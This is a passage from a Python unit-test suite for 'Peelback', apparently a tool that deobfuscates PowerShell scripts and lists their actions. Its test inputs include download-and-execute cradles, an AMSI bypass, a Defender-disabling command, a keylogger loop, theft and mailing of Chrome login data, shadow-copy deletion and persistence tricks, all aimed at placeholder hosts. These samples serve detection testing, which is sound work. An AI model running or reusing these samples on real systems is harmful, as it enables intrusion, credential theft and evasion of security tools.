                (". $env:F", ("unknown-code", "the script runs what $env:F names, and Peelback does not know what that is")),
                ("& $args[0]", ("unknown-code", "the script runs what $args[0] names, and Peelback does not know what that is"))):
            with self.subTest(code):
                if step:
                    self.assertIn(step, done(found))
                self.assertNotIn("7/2", said(found))
                self.assertNotIn(other, said(found))
        # An address that no step names is told, but no comment, no message, no name of a format and none that a step has.
        named = "The script also names these addresses, and Peelback did not see what it does with them: "
        self.assertIn(named + other, read(f"# http://example.org/c\nDo-Thing '{other}'; iwr http://example.org/x").notes)
        self.assertIn(named + other, read("iex ('Do-Thing ht'+'tp://old.example/d # ht'+'tp://example.org/c')").notes)
        for code, found in together(
                "# http://example.org/c\n$b='http://example.org/api'; iwr \"$b/items?x=$(Get-Date)\"", "Write-Host 'See http://example.org/doc (the manual)'",
                "$x='<Task xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\"/>'", "foreach($u in 'http://example.org/x@http://example.org/y'.Split('@')){iwr $u}"):
            with self.subTest(code):
                self.assertEqual([], found.notes)

    def test_a_bare_address_with_code_in_it(self):
        self.assert_fetches("$d = @{u = 'x'}; iwr http://example.org/$($d.u)")
        self.assert_fetches("$d = 'X'; iwr http://example.org/$($d.ToLower()) -OutFile a.exe")
        details = " ".join(detail for _, detail in done(read("$d = 'old'; $d = (Get-Date).Ticks; iwr http://$($d).example/d")))
        self.assertIn(".example/d", details)
        self.assertNotIn("old", details)

    def test_patterns_that_would_take_long(self):
        junk = "QUJD%%%~" * 3000
        self.assert_fetches(f"$d = '{junk}' -replace '%+~', ''; if ($d.Length -eq 12000) {{ iwr http://example.org/x }}")
        for search in (f"'{'a' * 30}' -match '{'(a|a)' * 30}b'", f"'{'a' * 5000}' -match 'a.*a.*a.*b'", f"'{' ' * 4000}' -match 'z*\\s*\\s*x'"):
            started = time.monotonic()
            self.assert_fetches(f"$null = {search}; iwr http://example.org/x")
            self.assertLess(time.monotonic() - started, 5)

    def test_braces_on_the_next_line(self):
        self.assert_fetches(
            "if ($true)\n" + " " * 300 + "{ iwr http://example.org/x }", "function f\n{\n iwr http://example.org/x\n}\nf", "foreach ($i in 'x')\n{\n iwr http://example.org/$i\n}",
            "try\n{\n iwr http://example.org/x\n}\ncatch\n{\n}", "$i = 0\ndo\n{\n iwr http://example.org/x\n $i++\n}\nwhile ($i -lt 1)",
            "class A\n{\n A()\n {\n iwr http://example.org/x\n }\n}\n$a = [A]::new()")

    def test_matches_and_regular_expressions(self):
        self.assert_fetches(
            "if ('u=<http://example.org/x>' -match '<(.+)>') { iwr $Matches[1] }",
            "'u=http://example.org/x' -match 'u=(?<addr>.+)' | Out-Null; iwr $Matches.addr",
            "iwr ([regex]::Match('k=http://example.org/x;', 'k=([^;]+);').Groups[1].Value)",
            "iex ([regex]::Replace('iAwAr http://example.org/x', 'A', ''))",
            "if ('abc' -notmatch 'x') { iwr http://example.org/x }")
        self.assertEqual(read("if ('abc' -cmatch 'B') { iwr http://example.org/x }").actions, [])

    def test_tables_json_and_builders(self):
        self.assert_fetches(
            "$h = @{u='http://example.org/x'}; foreach ($k in $h.Keys) { iwr $h[$k] }",
            "$h = @{u='http://example.org/x'}; $h.GetEnumerator() | % { iwr $_.Value }",
            "$c = '{\"U\": [\"http://example.org/x\"]}' | ConvertFrom-Json; iwr $c.u[0]",
            "$b = New-Object Text.StringBuilder; [void]$b.Append('http://example'); [void]$b.Append('.org/x'); iwr $b.ToString()",
            "Set-Item Variable:u 'http://example.org/x'; iwr $u",
            "$u = $true ? 'http://example.org/x' : 'none'; iwr $u",
            "$l = 'a', '#http://example.org/x' | Select-Object -Last 1; iwr $l.TrimStart('#')")

    def test_streams_copied_piece_by_piece(self):
        pack = zlib.compressobj(9, zlib.DEFLATED, -15)
        secret = base(pack.compress(HIDDEN.encode()) + pack.flush())
        start = (f"$i=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{secret}')); $o=New-Object IO.MemoryStream\n"
                 "$g=New-Object IO.Compression.DeflateStream($i,[IO.Compression.CompressionMode]::Decompress)\n$b=New-Object byte[] 64\n")
        for loop in ("while ($true) { $n=$g.Read($b,0,64); if ($n -le 0) { break }; $o.Write($b,0,$n) }",
                     "while (($n=$g.Read($b,0,$b.Length)) -gt 0) { $o.Write($b,0,$n) }",
                     "do { $n=$g.Read($b,0,$b.Length); if ($n -gt 0) { $o.Write($b,0,$n) } } while ($n -gt 0)"):
            found = read(start + loop + "\niex ([Text.Encoding]::UTF8.GetString($o.ToArray()))")
            self.assertIn(HIDDEN, decoded(found), loop)
        # A loop that does anything else is no plain copy.
        for loop in ("while (($n=$g.Read($b,0,64)) -gt 0) { $b[0]=$b[0] -bxor 1; $o.Write($b,0,$n) }",
                     "while (($n=$g.Read($b,0,64)) -gt 0) { $o.Write($b,0,1) }", "while ($false) { $n=$g.Read($b,0,64); $o.Write($b,0,$n) }"):
            found = read(start + loop + "\niex ([Text.Encoding]::UTF8.GetString($o.ToArray()))")
            self.assertNotIn(HIDDEN, decoded(found), loop)

    def test_characters_count_with_their_number(self):
        shifted = "".join(chr(ord(char) + 1) for char in HIDDEN)
        for code in (f"$o='';foreach($c in '{shifted}'.ToCharArray()){{$o+=[char]([int]$c-1)}};iex $o",
                     f"$s='{shifted}';$o='';for($i=0;$i -lt $s.Length;$i++){{$o+=[char]([int]$s[$i]-1)}};iex $o",
                     f"-join('{shifted}'.ToCharArray()|%{{[char]([int]$_-1)}})|iex"):
            self.assertIn(HIDDEN, decoded(read(code)), code)
        for number in ("[int]'4' + 1", "[int]([string]'4'[0]) + 1", "[int]'4'[0] - 47", "[int]([char[]]'4')[0] - 47"):
            self.assertIn(("run", "a5.exe"), done(read(f"$n = {number}; Start-Process \"a$n.exe\"")), number)
        self.assertIn(("run", "a.exe"), done(read("if ('abc'[0] -eq 'a') { Start-Process a.exe }")))

    def test_programs_of_windows_that_fetch(self):
        for (code, expected), found in together(
                ("curl.exe -s -o a.exe http://example.org/x", ("download", "http://example.org/x to a.exe")),
                ("curl.exe -O http://example.org/x?y", ("download", "http://example.org/x?y to x")),
                ("curl.exe -d secret http://example.org/x", ("send", "http://example.org/x")),
                ("curl.exe http://example.org/x", ("request", "http://example.org/x")),
                ("curl.exe -x http://proxy.example:1 -A 'http://bot.example/ 1' -sLo a.exe http://example.org/x",
                 ("download", "http://example.org/x to a.exe")),
                ("curl.exe -sdX http://example.org/x", ("send", "http://example.org/x")),
                ("curl.exe -X POST -o a.exe http://example.org/x", ("download", "http://example.org/x to a.exe")),
                ("curl.exe --doh-url http://dns.example/q -o a.exe http://example.org/x", ("download", "http://example.org/x to a.exe")),
                ("bitsadmin /transfer j http://old.example/d C:\\d.exe http://example.org/x C:\\a.exe",
                 ("download", "http://example.org/x to C:\\a.exe")),
                ("$r = ([wmiclass]'root\\cimv2:Win32_Process').Create('a.exe')", ("run", "a.exe (through WMI)")),
                ("$a = '-o','C:\\a.exe','http://example.org/x'; & curl.exe $a", ("download", "http://example.org/x to C:\\a.exe")),
                ("bitsadmin /transfer j /upload http://example.org/x C:\\a.exe", ("send", "http://example.org/x")),
                ("certutil -urlcache -split -f http://example.org/x a.exe", ("download", "http://example.org/x to a.exe")),
                ("bitsadmin /transfer j http://example.org/x C:\\a.exe", ("download", "http://example.org/x to C:\\a.exe")),
                ("$h=New-Object -ComObject MSXML2.XMLHTTP; $h.open('GET','http://example.org/x',$false)", ("request", "http://example.org/x")),
                ("([wmiclass]'Win32_Process').Create('a.exe')", ("run", "a.exe (through WMI)"))):
            with self.subTest(code):
                self.assertIn(expected, done(found))
        self.assertEqual({kind for kind, _ in done(read("certutil -hashfile a.exe"))}, {"run"})


class Steps(unittest.TestCase):
    def test_code_from_the_web_keeps_its_address(self):
        for code in ("IEX (New-Object Net.WebClient).DownloadString('http://example.org/p.ps1')",
                     "iwr -useb http://example.org/p.ps1 | iex", "$r = irm http://example.org/p.ps1; Invoke-Expression $r"):
            found = read(code)
            self.assertIn("unknown-code", kinds(found), code)
            self.assertIn("http://example.org/p.ps1", " ".join(detail for action, detail in every(found) if action == "unknown-code"))

    def test_web_requests(self):
        found = read("Invoke-RestMethod -Uri http://example.org/api -Method Post -Body $data\n"
                     "$p=@{Uri='http://example.org/sp';OutFile='C:\\t\\sp.bin'}; iwr @p\n"
                     "Start-BitsTransfer -Source http://example.org/b -Destination C:\\t\\b.bin\n"
                     "$h=[System.Net.Http.HttpClient]::new(); $h.PostAsync('http://example.org/post', $body)\n"
                     "$w = New-Object System.Net.WebClient; $w.UploadFile('http://example.org/up', 'C:\\x\\a.zip')")
        for piece in ("example.org/api", "http://example.org/sp to C:\\t\\sp.bin", "http://example.org/b to C:\\t\\b.bin",
                      "example.org/post", "example.org/up"):
            self.assertIn(piece, said(found))

    def test_sockets(self):
        found = read("$c = New-Object System.Net.Sockets.TcpClient('example.org', 4444)\n"
                     "$l = [System.Net.Sockets.TcpListener]::new(8080); $l.Start()\n"
                     "$t=New-Object Net.Sockets.TCPClient; $t.Connect('192.0.2.1',443)")
        for piece in ("example.org", "4444", "8080", "192.0.2.1"):
            self.assertIn(piece, said(found))

    def test_tasks_services_and_startup(self):
        found = read("$a = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-File C:\\t\\x.ps1'\n"
                     "Register-ScheduledTask -TaskName Updater -Action $a -Trigger (New-ScheduledTaskTrigger -AtLogOn)\n"
                     "New-Service -Name svcx -BinaryPathName 'C:\\t\\x.exe' -StartupType Automatic\n"
                     "New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name u -Value C:\\t\\u.exe\n"
                     "Add-Content $PROFILE 'iwr http://example.org/pr'", "install.ps1")
        persist = " ".join(detail for action, detail in every(found) if action == "persist")
        for piece in ("Updater", "svcx", "C:\\t\\x.exe", "C:\\t\\u.exe", "profile"):
            self.assertIn(piece.casefold(), persist.casefold())

    def test_protection_and_logs(self):
        found = read("Set-MpPreference -DisableRealtimeMonitoring $true\n"
                     "[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')"
                     ".GetField('amsiIn'+'itFailed','NonPublic,Static').SetValue($null,$true)\n"
                     "Clear-EventLog -LogName System\nSet-ExecutionPolicy Bypass -Scope CurrentUser -Force")
        self.assertIn("protection", kinds(found))
        self.assertIn("DisableRealtimeMonitoring", said(found))
        self.assertIn("Clear-EventLog", said(found))

    def test_wmi_subscription(self):
        found = read("$f=Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{Name='Demo'}\n"
                     "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd /c echo hi'")
        self.assertIn("persist", kinds(found))
        self.assertIn("echo hi", said(found))

    def test_native_code_and_keys(self):
        found = read("$src = @'\nusing System; using System.Runtime.InteropServices;\npublic class W {\n"
                     ' [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, uint b, uint c, uint d);\n'
                     ' [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int k);\n}\n\'@\n'
                     "Add-Type -TypeDefinition $src\n$p=[W]::VirtualAlloc(0,4096,0x3000,0x40)\n"
                     "while($true){ if([W]::GetAsyncKeyState(65)){ Add-Content $env:TEMP\\k.txt 'a' }; Start-Sleep 1 }")
        self.assertTrue({"native", "shellcode", "keys"} <= kinds(found), kinds(found))
        self.assertTrue(any(item["name"].endswith(".cs") for item in found.layers))

    def test_assembly_from_bytes(self):
        program = base(b"MZ" + bytes(62))
        found = read(f"$b=[Convert]::FromBase64String('{program}')\n[Reflection.Assembly]::Load($b).EntryPoint.Invoke($null,$null)")
        self.assertIn("assembly", kinds(found))
        self.assertTrue(any(item["data"].startswith(b"MZ") for item in found.layers))

    def test_screen_clipboard_archive_and_mail(self):
        found = read("$g=[Drawing.Graphics]::FromImage($bmp); $g.CopyFromScreen(0,0,0,0,$bmp.Size)\n$t=Get-Clipboard\n"
                     '$ck = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data"\nCopy-Item $ck C:\\t\\ld\n'
                     "Compress-Archive -Path C:\\t -DestinationPath C:\\t.zip\n"
                     "Send-MailMessage -To a@example.org -From b@example.org -Subject x -Attachments C:\\t.zip "
                     "-SmtpServer mail.example.org")
        for piece in ("Login Data", "C:\\t.zip", "mail.example.org"):
            self.assertIn(piece, said(found))
        self.assertTrue({"screen", "clipboard", "secrets"} <= kinds(found), kinds(found))

    def test_removing_itself(self):
        found = read("Remove-Item $MyInvocation.MyCommand.Path -Force", "clean.ps1")
        self.assertIn(("delete", "clean.ps1"), [(action, detail.rsplit("\\", 1)[-1]) for action, detail in done(found)])

    def test_other_languages_become_layers(self):
        found = read("cmd /c \"echo hi > %TEMP%\\z.txt\"\n"
                     "Start-Process powershell -ArgumentList '-nop','-c','iwr http://example.org/child'")
        self.assertIn("batch", {item["format"] for item in found.layers})
        self.assertIn("example.org/child", said(found))


class Flow(unittest.TestCase):
    def test_functions_blocks_jobs_and_pipelines(self):
        found = read("function Get-X { param($u) iwr $u }\nfunction Never { iwr http://example.org/never }\nGet-X http://example.org/fn\n"
                     "try { Get-Item x } catch { iwr http://example.org/catch }\n"
                     "switch($env:USERNAME){ 'a' { iwr http://example.org/switch } }\n"
                     "@('http://example.org/l1','http://example.org/l2') | ForEach-Object { Invoke-WebRequest $_ }\n"
                     "Start-Job -ScriptBlock { param($x) iwr $x } -ArgumentList http://example.org/job\n"
                     "class A { [void] Run() { iwr http://example.org/class } }\n"
                     "function P { begin { $a=1 } process { iwr http://example.org/process } end {} }\nP\n"
                     "1..2 | ForEach-Object -Parallel { iwr \"http://example.org/par$_\" } -ThrottleLimit 2")
        for name in ("fn", "catch", "switch", "l1", "l2", "job", "class", "process", "never", "par"):
            self.assertIn("example.org/" + name, said(found))
        self.assertIn("never", " ".join(detail for _, detail in done(found, may=True)))
        for (code, end), found in together(
                lambda row: row[0] + "; iwr http://example.org/$v",
                ("$v = 'a', 'b' | ForEach-Object { $_ } | Where-Object { $_ -ne 'a' }", "b"), ("$v = 3, 1, 2 | sort | select -Last 1", 3),
                ("$v = ('a', 'b' | % ToUpper) -join ''", "AB"), ("$v = ('a', 'b' | Measure-Object).Count", 2),
                ("$v = @{u='x'}, @{u='y'} | ? u -eq 'y' | select -ExpandProperty u", "y"),
                ("$m = @{a='x'}; $k = 'a'; $v = $m.$k", "x"), ("$b = { param($x) $x + 1 }; $v = & $b 2", 3),
                ("$b = { param($x) \"b$x\" }; $v = $b.Invoke('c')", "bc"), ("$s = ''; 1..3 | % { $s += $_ }; $v = $s", 123)):
            with self.subTest(code):
                self.assertIn(("request", f"http://example.org/{end}"), done(found))
        for test, found in together(
                lambda test: f"if ({test}) {{ iwr http://example.org/x }}",
                "'a.exe' -like '*.exe'", "'a' -notlike 'b*'", "'a', 'b' -contains 'B'", "'q' -notin 'a', 'b'", "'a.exe'.EndsWith('.exe')",
                "'a' -is [string]", "10 -gt '9'", "!$x", "@(1)"):
            with self.subTest(test):
                self.assertIn(("request", "http://example.org/x"), done(found))
        for code in ("while (!$done) { try { iwr http://example.org/x; $done = $true } catch { sleep 5 } }", "function Main { iwr http://example.org/x }; exit (Main)",
                     "function global:Get-It { iwr http://example.org/x }\nGet-It"):
            self.assertIn(("request", "http://example.org/x"), done(read(code)), code)
        # What nothing set so far may still be set in another way, and a step behind it stays in the report.
        for code in ("if ($x) { iwr http://example.org/x }", "try { Get-Foo } catch { $x = 1 }; if (!$x) { iwr http://example.org/x }",
                     "param($x); if (!$x) { iwr http://example.org/x }", "Invoke-Command -ComputerName s ([scriptblock]::Create('iwr http://example.org/x'))"):
            self.assertIn(("request", "http://example.org/x", True), [(item["action"], item["detail"], item["may"]) for item in read(code).actions], code)
        self.assertIn(("run", "calc.exe"), done(read("$w = New-Object -Com WScript.Shell; $w.Run('calc.exe')")))
        self.assertIn("unknown-code", str(done(read("function Run($s) { iex $s }\nRun (irm http://example.org/x)"))))

    def test_only_what_is_known_shows_as_certain(self):
        """Each script with what must stand in a certain step, and what must not."""
        a, b, x = "http://example.org/a", "http://example.org/b", "http://example.org/x"
        for (code, wanted, wrong), found in together(
                (f"function Get-Url{{return (irm {x}).url}}; $u=Get-Url; iwr $u -OutFile C:\\a.exe", "‹u› to C:\\a.exe", "Get-Url"),
                ('$n=whoami; Copy-Item C:\\a "C:\\$n.txt"', "C:\\a to C:\\‹n›.txt", "whoami.txt"),
                (f"if($c){{$u='{a}'}}else{{$u='{b}'}}; iwr $u", f"‹{a} or {b}›", None),
                (f"$u='{a}'; if($c){{$u=irm {x}}}; iwr $u", f"‹{a} or another value›", None),
                ("function f{if($env:X){return 'two'}; return 'one'}; $v=f; iwr $v", "‹two or one›", "two one"),
                ("$o=& 'C:\\t\\a.exe' -q; if(& 'C:\\t\\b.exe'){1}; [void](& 'C:\\t\\c.exe' -z)", ("a.exe -q", "b.exe", "c.exe -z"), None),
                (f"conhost --headless mshta {x}; function tar{{1}}; tar -x", f"conhost --headless mshta {x}", "tar"),
                ("'x' > C:\\d\\c.txt; echo hi >> C:\\l.txt; C:\\a.exe 2>$null", ("C:\\d\\c.txt", "C:\\l.txt"), "('write', '$null"),
                ("$a=New-ScheduledTaskAction 'C:\\a.exe'; $b=New-ScheduledTaskAction 'C:\\b.exe'; Register-ScheduledTask t1 -Action $a; "
                 "Register-ScheduledTask t2 -Action $b", ("t1: C:\\a.exe", "t2: C:\\b.exe"), "t1: C:\\b.exe"),
                ("$l='/a','/b'; Start-Process C:\\c.exe $l; $p='C:\\a.dll'; rundll32.exe $p,Run", ("c.exe /a /b", "C:\\a.dll,Run"), "‹"),
                ("Remove-Item C:\\a,C:\\b; Remove-Item C:\\w -WhatIf", ("C:\\a", "C:\\b"), "C:\\w"),
                ("iwr (1+'2.5'); iwr ($q+'/x')", ("‹1+'2.5'›", "‹q›/x"), "12.5"),
                (f"i''ex (i''rm {x})", ("the answer from the web", x), None),
                (f"irm {x}|&(gal ie*)", "the answer from the web", None)):
            with self.subTest(code):
                told = str(done(found)).replace("\\\\", "\\").replace("\\'", "'")
                for piece in (wanted,) if isinstance(wanted, str) else wanted:
                    self.assertIn(piece, told)
                if wrong:
                    self.assertNotIn(wrong, told)

    def test_code_that_is_not_known_opens_the_variables_of_its_scope(self):
        """What such code may have changed shows as something that may happen. What is set behind it is certain again."""
        old, new, x = "http://old.example/d", "http://example.org/new", "http://example.org/x"
        given = f"$u='{old}'; $l='{old}','{old}2'; $h=@{{u='{old}'}}; $b={{iwr {old}}}; $c='iwr {old}'; "
        for unread in ("iex ('$u=\"http://example.org/'+$env:COMPUTERNAME+'\"')", f"irm {x} | iex", ". $env:Q", ". C:\\none.ps1"):
            for use, found in together(
                    lambda use: f"{given}{unread}; {use}",
                    "iwr $u", "iwr \"$u\"", "iwr $h.u", "foreach($i in $l){iwr $i}", "$l|%{iwr $_}", "& $b", "iex $c", "$t=$u+'/2'; iwr $t",
                    "function f($a){iwr $a}; f $u", "function f{$u}; $t=f; iwr $t", "function g{1}; function f{if(g){$u}; $n=g}; $t=f; iwr $t", "$p=@{Uri=$u}; iwr @p", "if($u){iwr $u}"):
                with self.subTest((unread, use)):
                    self.assertNotIn(old, str(done(found)))
                    self.assertIn(old, str(done(found, True)))
            for given_anew in (f"$u='{new}'", f"$u,$n='{new}',1", f"Set-Variable u '{new}'"):
                self.assertIn(("request", new), done(read(f"{given}{unread}; {given_anew}; iwr $u")), (unread, given_anew))
        for apart in ("& {iex $env:Q}", "function g{iex $env:Q}; g", "powershell -c $env:Q"):  # These have variables of their own.
            self.assertIn(("request", old), done(read(f"{given}{apart}; iwr $u")), apart)
        key = ",".join(map(str, range(32)))
        secret = base(_aes(bytes(range(32)), "cbc", bytes(16), _pad(f"iwr {x}".encode()), True))
        found = read(f"$k={key}; $d=[Convert]::FromBase64String('{secret}'); iex $env:Q; $a=[Security.Cryptography.Aes]::Create(); $a.Key=[byte[]]$k; "
                     "$a.IV=New-Object byte[] 16; iex ([Text.Encoding]::UTF8.GetString($a.CreateDecryptor().TransformFinalBlock($d,0,$d.Length)))")
        self.assertEqual(done(found, True), [("request", x)])  # A payload is still opened.

    def test_arguments_of_the_script_are_not_known(self):
        steps = "iwr http://example.org/x -OutFile C:\\a.exe; start C:\\a.exe"
        for code, found in together(
                f"if (!$args) {{ exit }}; {steps}", f"if ($args) {{ {steps} }}", f"if ($args.Count -eq 0) {{ exit }}; {steps}",
                f"if ($args[0] -ne 'go') {{ exit }}; {steps}", f"switch ($args[0]) {{ 'go' {{ {steps} }} }}",
                f"param([switch]$Go) if (!$Go) {{ exit }}; {steps}", f"param([switch]$Go) if (!$PSBoundParameters.Count) {{ exit }}; {steps}"):
            with self.subTest(code):
                self.assertEqual((done(found), done(found, True)), ([], [("download", "http://example.org/x to C:\\a.exe"), ("run", "C:\\a.exe")]))
        found = read("function f([switch]$s){ if($s -or $args){start b.exe}else{start c.exe} }; f; f -s")  # Of a call they are.
        self.assertEqual((done(found), done(found, True)), ([("run", "c.exe"), ("run", "b.exe")], []))

    def test_splatting_and_here_strings(self):
        found = read("$h=@{FilePath='cmd.exe';ArgumentList='/c','echo 1';WindowStyle='Hidden'}\nStart-Process @h")
        self.assertIn("echo 1", said(found))
        found = read('$c = @"\niwr http://example.org/here\n"@\nInvoke-Command -ScriptBlock ([scriptblock]::Create($c))')
        self.assertIn("example.org/here", said(found))

    def test_endless_loops_end_and_say_so(self):
        for code in ("while($true){ Start-Sleep 1; $i++ }",
                     "for(;;){ try { iex (irm http://example.org/c2) } catch {}; Start-Sleep 60 }",
                     "do { $n++ } while ($true)\niwr http://example.org/after"):
            start = time.time()
            found = read(code, seconds=15)
            self.assertLess(time.time() - start, 15, code)
            self.assertIn("loop", " ".join(found.notes).casefold(), code)

    def test_padding_and_long_loops_do_not_hide_the_step_behind_them(self):
        step = ("run", "b.exe")
        for name, front in (("blank lines", "\n" * 200_000), ("lines of blanks", " \r\n" * 70_000),
                            ("a comment", "<#\n" + ("x" * 64 + "\n") * 3_000 + "#>\n"), ("comments", ("# " + "x" * 60 + "\n") * 3_000),
                            ("$(1)", '$z = "' + "$(1)" * 25_000 + '"\n'), ("$( ) that is only text", '$z = "' + "`$(" * 25_000 + '"\n'),
                            ("comments in $( )", '$z = "' + "$(<#a#>1)" * 10_000 + '"\n'), ("open $(", '$z = "' + "$(a " * 25_000 + '"\n'),
                            ("blanks", "#requires" + "\t" * 60_000 + "-RunAsAdministrator\n"),
                            ("dots", "$z = '" + "65." * 100_000 + "'\n"), ("blank lines in a list", "$z = @(" + "\n" * 50_000 + "(& git status))\n"),
                            ("calls on a long source", "$z = " + "$a+" * 20_000 + "1\n" + "$z.Invoke(1);" * 4_000 + "\n"),
                            *((unit * 3, "$z = $a" + unit * (50_000 // len(unit)) + "\n") for unit in (
                                ".b()", "[0]", "[int]", "[", "${", "$_[", ">", "> a ", ">(", "#>", '`"', ".$a")),
                            *((unit, "$z = $a;" + unit * 3_000 + ")" * 3_000 + "\n") for unit in (">(", "&(", ".b(", "iex (", ". $(")),
                            ("shells in shells", "powershell " * 5_000 + "\n"), ("signs of cmd", 'cmd /c "' + "&" * 50_000 + '"\n')):
            with self.subTest(name):
                start = time.time()
                self.assertIn(step, done(read(front + "Start-Process b.exe", seconds=15)))
                self.assertLess(time.time() - start, 15)
        found = read("$i=0; while ($i -lt 100000000) { $i++; $s += 'a' }; Start-Process b.exe", seconds=15)
        self.assertIn(step, every(found))
        self.assertIn(step, done(read("function a { a }; a; $z = 'iex $z'; iex $z; Start-Process b.exe", seconds=15)))


class Ordinary(unittest.TestCase):
    def test_an_admin_script_stays_calm(self):
        found = read("""<#
.SYNOPSIS
  Rotates log files.
#>
[CmdletBinding()]
param([Parameter(Mandatory=$true)][string]$Path, [int]$Days = 30)
Set-StrictMode -Version Latest
function Write-Log { param([string]$Message) Add-Content -Path (Join-Path $Path 'rotate.log') -Value $Message }
if (-not (Test-Path $Path)) { throw "No such folder: $Path" }
$old = Get-ChildItem -Path $Path -Filter *.log | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-$Days) }
foreach ($file in $old) {
  try { Compress-Archive -Path $file.FullName -DestinationPath "$($file.FullName).zip"; Remove-Item $file.FullName; Write-Log "Rotated" }
  catch { Write-Log "Failed: $_" }
}
Get-Service -Name Spooler | Format-Table Name,Status
""", "rotate.ps1")
        self.assertLessEqual(kinds(found), {"write", "append", "delete", "archive"})
        self.assertEqual(found.layers, [])
        self.assertLess(score_report({**found.report("powershell"), "input": {"name": "rotate.ps1"}})["value"], 40)

    def test_a_module_uses_the_defaults_of_its_functions(self):
        found = read("""[CmdletBinding()]
param()
function Write-Log {
    param([Parameter(Mandatory)][string]$Message, [string]$Path = "$env:ProgramData\\App\\app.log")
    Add-Content -Path $Path -Value $Message
}
function Get-Age([datetime]$When) { (New-TimeSpan -Start $When -End (Get-Date)).Days }
Export-ModuleMember -Function Write-Log, Get-Age
""", "logging.psm1")
        self.assertEqual(every(found), [("append", "%PROGRAMDATA%\\App\\app.log")])

    def test_a_command_with_commas_is_no_long_script(self):
        for code in ("$w = New-Object (\"{0}{1}\" -f 'Net','.WebClient')", "$x = New-Object Foo.Bar $a,$b"):
            self.assertEqual(read(code + "\niwr http://example.org/x").notes, [], code)

    def test_harmless_code_gives_no_step(self):
        for (script, steps), found in together(
                ("[IO.Compression.ZipFile]::OpenRead('C:\\Data\\in.zip')", []), ("configuration W { Node $NodeName { } }", []),
                ("configuration W { node a.js { } }; & { node a.js { } }", [("run", "node a.js { }")]),
                ("function f { node a.js { } }; configuration W { f }", [("run", "node a.js { }")])):
            with self.subTest(script):
                self.assertEqual(every(found), steps)

    def test_an_installer(self):
        found = read('#Requires -RunAsAdministrator\nparam([string]$Target = "$env:ProgramFiles\\App")\n'
                     "if (-not (Test-Path $Target)) { New-Item -ItemType Directory -Path $Target | Out-Null }\n"
                     'Copy-Item -Path "$PSScriptRoot\\files\\*" -Destination $Target -Recurse -Force\n'
                     'Write-Host "Installed to $Target"\n', "setup.ps1")
        self.assertLessEqual(kinds(found), {"write", "copy"})

    def test_nothing_goes_missing_without_a_word(self):
        missed, unknown = "Peelback did not get to these commands", "Peelback does not follow these commands"
        found = read("Start-Process a.exe\nif ($false) { & 'C:\\c.exe' }\nexit\nStart-Process b.exe # Stop-Process\n'Stop-Service x'\n"
                     "s`T`op-SerVice y\niex $z; Remove-Item q; New-Service w v; spps 5")
        self.assertIn(missed + ", so they are not in the list: Start-Process b.exe, Stop-Service y, Invoke-Expression $z, Remove-Item q, "
                      "New-Service w v (and 2 more).", found.notes)
        found = read("Foo-Bar 1; Get-Date; function f { hostname }; f; $x = Bar-Foo | Out-Null; & 'Baz-Foo'; [Parameter(Mandatory)]$q = 1")
        self.assertIn(unknown + ", so what they do is not in the list: Foo-Bar, Bar-Foo, Baz-Foo.", found.notes)
        found = read("$n = Read-Host; [Diagnostics.Process].GetMethod($n).Invoke($null, @('a.exe')); $x.GetType().GetMethod('Foo').Invoke($x, 1)")
        self.assertIn(unknown + ", so what they do is not in the list: [Diagnostics.Process].GetMethod($n).Invoke.", found.notes)
        found = read("Get-Process | Export-Csv; 'x' | Set-Content; sp IIS:\\a b c; Copy-Item; Get-Process | Tee-Object -Variable a; Add-Type -AssemblyName b; ni env:a")
        self.assertEqual(found.notes, [unknown + ", so what they do is not in the list: Export-Csv, Set-Content, Set-ItemProperty, Copy-Item."])
        for quiet, found in together(
                "switch ($args[0]) { start { Start-Service X } stop { Stop-Service X } }", "enum Mode { copy; kill; start }",
                "switch ($a) { kill { switch ($b) { copy { 1 } } } default { 2 } }", "saps `\n  a.exe; $b = { Stop-Service x }; & $b; &('Start' + '-Process') c.exe; 1..2 | % { ri $_ }; ./d.exe; exit",
                "[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime] | Out-Null",
                "powershell -c 'Start-Process a.exe'; iex 'Stop-Service x'; $t = @{ a = 1; Start = 2 }; Get-Help Start-Process",
                "Join-Path ${env:ProgramFiles(x86)} 'Tool'; Get-ADUser -Filter {Enabled -eq $true}; sc.exe create U binPath= C:\\x.exe start= auto",
                "$u = 'http://example.org/x'\n.\\curl.exe -o a.exe $u",
                "function Start-Process { Write-Host $args }; Start-Process a.exe; Start-Process a.exe; enum Shell { cmd; powershell }"):
            with self.subTest(quiet):
                self.assertFalse([note for note in found.notes if note.startswith((missed, unknown))])
        copies = ("delete", "the copies that Windows keeps to restore files (shadow copies or backups)")
        amsi = ("$a=[Ref].Assembly.GetTypes();foreach($b in $a){if($b.Name -clike 'A*s'){$c=$b}};$d=$c.GetFields('NonPublic,Static');"
                "foreach($e in $d){if($e.Name -like '*d'){$f=$e}};$f.SetValue($null,$true)")
        task = ("$s=New-Object -ComObject Schedule.Service;$s.Connect();$d=$s.NewTask(0);$a=$d.Actions.Create(0);$a.Path='C:\\a.exe';"
                "$s.GetFolder('\\').RegisterTaskDefinition('T',$d,6,$null,$null,3)")
        for (script, step), found in together(
                ("./b.exe", ("run", "./b.exe")), ("C:/t/b.exe /S", ("run", "C:/t/b.exe /S")), ("vssadmin delete shadows /all", copies),
                ("Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}", copies), ("wmic shadowcopy delete", copies),
                ("foreach($s in (gwmi Win32_ShadowCopy)){$s.Delete()}", copies),
                ("Get-CimInstance Win32_ShadowCopy | ? {$_.ID} | Remove-CimInstance", copies),
                ("(gwmi Win32_Process -Filter \"Name='a.exe'\").Terminate()", ("end-process", "a.exe")),
                (amsi, ("protection", "the check of scripts by antivirus programs or the event log: $f.SetValue($null,$true)")),
                (task, ("persist", "scheduled task T: C:\\a.exe")),
